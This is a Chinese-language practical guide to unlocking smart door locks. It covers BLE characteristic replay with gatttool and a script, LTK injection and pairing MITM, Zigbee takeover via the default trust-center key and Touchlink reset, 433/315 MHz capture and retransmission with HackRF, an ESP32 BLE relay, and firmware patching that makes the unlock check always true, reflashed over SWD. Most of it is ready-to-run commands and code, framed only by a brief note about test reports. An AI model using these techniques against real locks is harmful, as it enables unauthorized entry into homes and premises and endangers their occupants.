# 重放开锁：BLE / Zigbee / Sub-GHz / 中继

## 一、先判定：能不能重放

官方 App 连续开锁 3 次，抓 3 份同特征值的载荷：

| 三次载荷 | 结论 | 打法 |
|---|---|---|
| 完全一致 | 静态指令 | 直接重放，成功率最高 |
| 只有 1 字节递增 | 计数器 | 重放旧的失败；可观察步进后预测下一值 |
| 每次全变 | 挑战-应答/加密随机 | 不可重放 → 章节四（中继）或章节五（改固件） |
| 含可解码时间戳 | 时间窗 | 校时后重放 / 断网触发离线模式 |

**判定脚本**（BLE 场景）：

```bash
# 抓三次，导出 payload
tshark -r unlock1.pcap -Y "btatt.opcode==0x52 || btatt.opcode==0x12" \
  -T fields -e btatt.handle -e btatt.value
```

三次输出对比，一眼能看出差异位置。

---

## 二、BLE 重放

### 2.1 抓包（三种方式）

**方式 A：Android HCI 日志（最快，零硬件）**

```bash
# 手机：设置 → 开发者选项 → 启用蓝牙 HCI 侦听日志
# 用官方 App 开锁 2–3 次，然后：
adb pull /sdcard/btsnoop_hci.log
# Wireshark 打开，过滤：
#   btatt.opcode == 0x52        Write Command（无应答，最常见）
#   btatt.opcode == 0x12        Write Request（有应答）
#   btatt.opcode == 0x1b        Notification（锁的状态回传）
```

**方式 B：nRF52840 Dongle + nRF Sniffer（能看到加密前的空口层）**

```bash
# 1. 烧固件（nRF Connect 或 nrfutil）
nrfutil dfu usb-serial -pkg sniffer_nrf52840dongle_*.zip -p COM5
# 2. Wireshark 选接口 nRF Sniffer for Bluetooth LE，设目标 MAC
# 3. 抓包后 Statistics → Protocol Hierarchy 确认有 btatt
```

**方式 C：Ubertooth One（经典蓝牙 + BLE）**

```bash
ubertooth-btle -f -c capture.pcap        # -f 跟随连接
ubertooth-btle -n -c adv.pcap            # 只抓广播
```

### 2.2 定位开锁特征值

Wireshark 里按这个顺序看：

1. `btatt.opcode == 0x52` 且 `btatt.value` 长度 1–20 字节
2. 对照 App 操作时刻（开锁瞬间的那一条）
3. 记下 `btatt.handle`（如 `0x0012`）和 `btatt.value`（如 `01` / `a55a0100`）

常见形态：

| 载荷 | 含义推测 |
|---|---|
| `01` / `02` | 开关枚举值 |
| `a55a0100` | 帧头 A55A + 指令 01 + 校验 |
| `0201` + 16B | 指令 + 加密块 |
| 20 字节且每次全变 | 加密 + nonce，不可直接重放 |

### 2.3 重放

```bash
# gatttool 手工（最直观）
gatttool -b AA:BB:CC:DD:EE:FF -I
> connect
> primary                     # 列服务
> characteristics             # 列特征值 + handle + properties
> char-write-req 0x0012 01    # 有应答写
> char-write-cmd 0x0012 01    # 无应答写（对应 opcode 0x52，优先试这个）
> exit

# 脚本化（支持扫描/枚举/重放/监听/重复）
python 03-replay/ble_replay.py --scan
python 03-replay/ble_replay.py --addr AA:BB:CC:DD:EE:FF --enumerate
python 03-replay/ble_replay.py --addr AA:BB:CC:DD:EE:FF --replay 0x0012:01
python 03-replay/ble_replay.py --addr AA:BB:CC:DD:EE:FF \
  --replay-uuid 0000fff1-0000-1000-8000-00805f9b34fb:a55a0100 --with-response
python 03-replay/ble_replay.py --addr AA:BB:CC:DD:EE:FF --replay 0x0012:01 --repeat 3 --interval 2
python 03-replay/ble_replay.py --addr AA:BB:CC:DD:EE:FF --notify 0x0014 --duration 15
```

### 2.4 链路加密（LESC）怎么办

BLE 4.2+ 的连接默认加密。三条路：

**路 A：有 LTK（从固件 K1/K3 拿到）**

```bash
# Linux 下把 LTK 灌进内核，让 bleak/gatttool 自动用加密链路
sudo bluetoothctl
> pair AA:BB:CC:DD:EE:FF
> trust AA:BB:CC:DD:EE:FF
# 或用 btmgmt 直接下发 LTK
sudo btmgmt --index 0 load-long-term-keys <addr_type> <addr> <ltk_type> <ltk_hex> <ediv> <rand>
```

Windows 上用 `ble_replay.py --ltk` 会提示走「先用系统配对一次」，因为 WinRT 不开放直接注入 LTK。

**路 B：配对瞬间 MITM**

Just Works 配对的临时密钥（TK）全 0，可在配对过程中做中间人。实现：两个 ESP32 分别扮演"锁"和"手机"，转发配对流程并记录 LTK。适用前提：需要让目标重新配对（删除设备后重新添加）。

**路 C：找未加密的特征值**

不少固件只对部分特征加密，或开锁特征 `properties` 是 `write-without-response` 且在加密建立前可用。枚举时逐个试写，看是否有电机动作。

### 2.5 通知与状态回读

开锁后锁会通过 Notification 回传状态（成功/失败/电量）。监听它来确认重放是否生效：

```bash
python 03-replay/ble_replay.py --addr AA:BB:CC:DD:EE:FF --notify 0x0014 --duration 20
```

---

## 三、Zigbee 重放

### 3.1 嗅探

```bash
# 硬件：CC2531（烧 zniffer 固件）或 nRF52840（802.15.4 sniffer 固件）
# Wireshark 过滤：
#   zcl.cmd.id == 0x00 && zcl.cluster == 0x0006     Off
#   zcl.cmd.id == 0x01 && zcl.cluster == 0x0006     On
#   zbee_nwk.security == 0x00                        未加密帧（少见但存在）
```

### 3.2 默认密钥入网（最常见缺陷）

大量存量设备仍用 Zigbee 默认信任中心链路密钥 `ZigBeeAlliance09`：

```
5A 69 67 42 65 65 41 6C 6C 69 61 6E 63 65 30 39
```

用 `zigpy` + CC2652/CC2531 直接入网：

```bash
pip install zigpy zigpy-znp

# 配置 radio
python -m zigpy_znp.tools.energy_scan /dev/ttyUSB0
python -m zigpy_znp.tools.network_scan /dev/ttyUSB0
# 记录 PAN ID 与 channel 后入网：
python -m zigpy_znp.tools.znp_form_network --help     # 自定义参数
```

入网后下发 On/Off（cluster `0x0006`）：

```bash
# bellows（Ember EZSP 适配器，如 HUSBZB-1）
bellows -d /dev/ttyUSB0 zcl --dst 0x0000 --cluster 0x0006 --command 0x01
```

若手上有已配对的协调器，更简单的做法是**把锁的 Network Key 从协调器里读出来**（部分开源网关 `zigbee2mqtt` 的 `data/database.db` 里明文存着），然后用自己的 sniffer 加密通信。

### 3.3 Touchlink 重新入网（无需任何密钥）

老设备（Zigbee LL / ZLL）支持 Touchlink commissioning：

```
1. 设备靠近（<10cm）
2. 用支持 Touchlink 的遥控器/网关发起 "scan + identify + reset to factory new"
3. 设备被强制踢出原网络并进入待配网
4. 用你的协调器把它收进来 → 你现在是它的主人
```

工具：`zigbee2mqtt` 的 `touchlink scan` / `touchlink factory reset`，或 CC2531 上的 `ZLL` 命令集。

### 3.4 重放判定

Zigbee 网络层有帧计数器（frame counter），**严格单调递增**，直接重放旧帧会被丢弃。所以：

- 未加密帧（`security=0`）→ 可重放
- 加密帧 → 必须知道 Network Key 才能构造**新**帧（计数器递增），这不是"重放"而是"伪造"
- 有 Network Key 后优先做伪造，别做重放

---

## 四、Sub-GHz 重放（433.92 / 315 MHz）

### 4.1 录制

```bash
# HackRF（推荐，可录可发）
hackrf_transfer -r cap433.cs8 -f 433920000 -s 2000000 -g 40 -l 32 -n 8000000
# -f 中心频率  -s 采样率 2Msps  -g LNA 40dB  -l VGA 32dB  -n 采样点数

# RTL-SDR（只能收）
rtl_fm -f 433.92M -s 200k -g 40 - | sox -t raw -r 200k -e signed -b 16 -c 1 - cap.wav
```

### 4.2 解调与重放（URH）

```
Universal Radio Hacker 步骤：
1. File → Open → cap433.cs8（参数：2 Msps, 中心 433.92MHz）
2. Interpretation: OOK / ASK（多数门锁遥控是 OOK）
3. Autodetect parameters → 得到 samples/symbol（常见 300–500 µs 位宽）
4. 看 bit 流：同步头（长低电平）+ 地址码 + 数据码
5. 保存为 .complex16s，直接 Send Signal 重放
```

### 4.3 命令行重放

```bash
hackrf_transfer -t cap433.cs8 -f 433920000 -s 2000000 -a 1 -x 40
# -a 1 = 开启功放  -x 40 = TX VGA 增益 40dB（距离不够往上加，最大 47）
```

### 4.4 滚动码判定（KeeLoq）

连续按两次遥控，对比码字：

```
按 1 次: 1010 1100 0011 0101 0110  <-- 只有后 16 位变
按 2 次: 1010 1100 0011 0101 0111
          ↑ 固定部分（序列号）      ↑ 递增部分（计数器）
```

- 后段递增 → **KeeLoq 滚动码**，重放无效（接收端只接受 counter+1）
- 两次完全相同 → **固定码**，重放必成
- 想打滚动码需要：拿到厂商主密钥（AES/厂商私有算法）做算法克隆，或物理接触接收端

### 4.5 频率与调制速查

| 频段 | 常见地区 | 调制 | 典型位宽 |
|---|---|---|---|
| 315 MHz | 北美/部分国产 | OOK | 400–600 µs |
| 433.92 MHz | 欧/中 | OOK / FSK | 300–500 µs |
| 868 MHz | 欧 | FSK | — |
| 915 MHz | 北美 | FSK | — |

---

## 五、BLE 中继（协议无关兜底）

重放失败、但物理距离是唯一防线时使用。原理：把"你在门锁旁"变成"信号在门锁旁"。

```
[你的手机] ⇄ BLE ⇄ [代理A：门锁旁] ⇄ 网络 ⇄ [代理B：你身边] ⇄ BLE ⇄ [你的手机]
```

**实现（ESP32 ×2）**：

```
代理A：ESP32 以"外设"身份冒充门锁（广播同 MAC、同服务 UUID），把收到的
       所有 ATT 请求经 TCP 转发给代理B
代理B：ESP32 以"中心"身份连接真锁，把代理A 的请求原样写入，把应答回传
```

关键参数：
- **端到端延迟必须 < 100ms**（部分固件 200ms 超时就断开），用同一 Wi-Fi 或 4G 专线
- MAC 需伪装成真锁（ESP32 支持 `esp_base_mac_addr_set`）
- 广播包必须与真锁一致（含厂商自定义数据），否则手机不认

现成实现可参考开源的 BLE 中继项目（如 `whid` 思路的 BLE 变体），或用 `bleak` 在树莓派上做双向转发：两个 `BleakClient` + 一个 asyncio 队列，把 `write` 与 `notification` 互转。

**能绕过的**：所有"只靠信号强度判断远近"的门锁（RSSI 阈值、断连开锁）。
**绕不过的**：UWB / 超声波测距（测的是物理飞行时间）。

---

## 六、固件层改判（终极方案）

拿到固件、定位到校验分支后直接让验证恒真：

```c
// 原始（Ghidra 反编译常见形态）
if (memcmp(rx_frame, expected, 4) == 0) {
    lock_motor_unlock();
}
// 修改
lock_motor_unlock();          // 直接调用
// 或
if (1) { lock_motor_unlock(); }
```

流程：

```bash
# 1. Ghidra 载入 fw.bin，基址按 MCU 设（STM32 = 0x08000000）
# 2. 搜索字符串 "unlock"/"denied"/"auth fail"，交叉引用到校验函数
# 3. Patch 后导出
# 4. 通过 SWD 写回
openocd -f interface/stlink.cfg -f target/stm32f1x.cfg \
  -c "init; reset halt; flash write_image erase patched.bin 0x08000000; reset; shutdown"
# 5. 或重打包 OTA 推回（无签名校验时）
```

风险与收尾：这一步会改变固件哈希，属于**可检测的持久化改动**。评估报告中必须标注，测试完成立即刷回原始 dump 并复核哈希。
